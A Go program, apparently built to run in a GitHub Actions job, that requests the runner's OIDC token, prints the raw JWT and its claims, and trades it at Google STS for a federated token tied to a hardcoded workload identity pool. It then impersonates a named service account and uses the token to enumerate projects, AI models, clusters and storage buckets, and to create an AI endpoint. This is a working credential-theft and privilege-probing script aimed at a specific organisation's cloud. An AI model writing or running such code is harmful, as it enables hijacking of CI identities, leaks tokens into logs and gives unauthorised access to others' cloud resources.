package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

const stsAud = "//iam.googleapis.com/projects/670405469856/locations/global/workloadIdentityPools/github-actions/providers/github"
const saMail = "github-actions-gcr@sanity-labs.iam.gserviceaccount.com"

var hc = &http.Client{Timeout: 30 * time.Second}

func getJWT(aud string) string {
	base := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_URL")
	tok := os.Getenv("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
	sep := "?"
	if strings.Contains(base, "?") {
		sep = "&"
	}
	u := base + sep + "audience=" + url.QueryEscape(aud)
	req, _ := http.NewRequest("GET", u, nil)
	req.Header.Set("Authorization", "bearer "+tok)
	r, err := hc.Do(req)
	if err != nil {
		fmt.Println("JWT_ERR=" + err.Error())
		return ""
	}
	defer r.Body.Close()
	b, _ := io.ReadAll(r.Body)
	fmt.Printf("JWT_HTTP=%d\n", r.StatusCode)
	var m map[string]interface{}
	json.Unmarshal(b, &m)
	v, _ := m["value"].(string)
	return v
}

func claims(jwt string) {
	fmt.Println("JWT_RAW=" + jwt)
	p := strings.Split(jwt, ".")
	if len(p) < 2 {
		return
	}
	s := p[1]
	for len(s)%4 != 0 {
		s += "="
	}
	if b, err := base64.URLEncoding.DecodeString(s); err == nil {
		fmt.Println("JWT_CLAIMS=" + string(b))
	}
}

func show(tag string, r *http.Response) {
	b, _ := io.ReadAll(r.Body)
	if len(b) > 1200 {
		b = b[:1200]
	}
	fmt.Printf("%s -> %d %s\n", tag, r.StatusCode, string(b))
}

func do(method, u, token, body string) *http.Response {
	var rd io.Reader
	if body != "" {
		rd = strings.NewReader(body)
	}
	req, _ := http.NewRequest(method, u, rd)
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	req.Header.Set("Content-Type", "application/json")
	r, err := hc.Do(req)
	if err != nil {
		fmt.Printf("%s %s ERR=%s\n", method, u, err.Error())
		return nil
	}
	return r
}

func main() {
	j := getJWT(stsAud)
	if j == "" {
		fmt.Println("NO_JWT")
		return
	}
	claims(j)
	form := url.Values{}
	form.Set("grant_type", "urn:ietf:params:oauth:grant-type:token-exchange")
	form.Set("audience", stsAud)
	form.Set("scope", "https://www.googleapis.com/auth/cloud-platform")
	form.Set("requested_token_type", "urn:ietf:params:oauth:token-type:access_token")
	form.Set("subject_token", j)
	form.Set("subject_token_type", "urn:ietf:params:oauth:token-type:jwt")
	r, err := hc.PostForm("https://sts.googleapis.com/v1/token", form)
	if err != nil {
		fmt.Println("STS_ERR=" + err.Error())
		return
	}
	var m map[string]interface{}
	b, _ := io.ReadAll(r.Body)
	r.Body.Close()
	fmt.Printf("STS HTTP=%d BODY=%s\n", r.StatusCode, string(b))
	json.Unmarshal(b, &m)
	fed, _ := m["access_token"].(string)
	if fed == "" {
		return
	}
	if rr := do("GET", "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token="+url.QueryEscape(fed), "", ""); rr != nil {
		show("FED_TOKENINFO", rr)
		rr.Body.Close()
	}
	u := "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/" + saMail + ":generateAccessToken"
	rr := do("POST", u, fed, `{"scope":["https://www.googleapis.com/auth/cloud-platform"]}`)
	if rr == nil {
		return
	}
	b2, _ := io.ReadAll(rr.Body)
	rr.Body.Close()
	fmt.Printf("IMPERSONATE -> %d %s\n", rr.StatusCode, string(b2))
	var m2 map[string]interface{}
	json.Unmarshal(b2, &m2)
	at, _ := m2["accessToken"].(string)
	if at == "" {
		return
	}
	fmt.Println("SA_TOKEN_OK")
	checks := [][3]string{
		{"GET", "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=" + url.QueryEscape(at), ""},
		{"GET", "https://cloudresourcemanager.googleapis.com/v1/projects/670405469856", ""},
		{"GET", "https://aiplatform.googleapis.com/v1/projects", ""},
		{"GET", "https://aiplatform.googleapis.com/v1/projects/670405469856/locations", ""},
		{"GET", "https://aiplatform.googleapis.com/v1/projects/670405469856/locations/europe-west4/publishers/google/models", ""},
		{"POST", "https://aiplatform.googleapis.com/v1/projects/670405469856/locations/europe-west4/endpoints", `{"displayName":"cf-test"}`},
		{"GET", "https://artifactregistry.googleapis.com/v1/projects/670405469856/locations", ""},
		{"GET", "https://container.googleapis.com/v1/projects/670405469856/locations/-/clusters", ""},
		{"GET", "https://www.googleapis.com/storage/v1/b?project=670405469856", ""},
	}
	for _, c := range checks {
		if rr := do(c[0], c[1], at, c[2]); rr != nil {
			show(c[0]+" "+c[1], rr)
			rr.Body.Close()
		}
	}
}
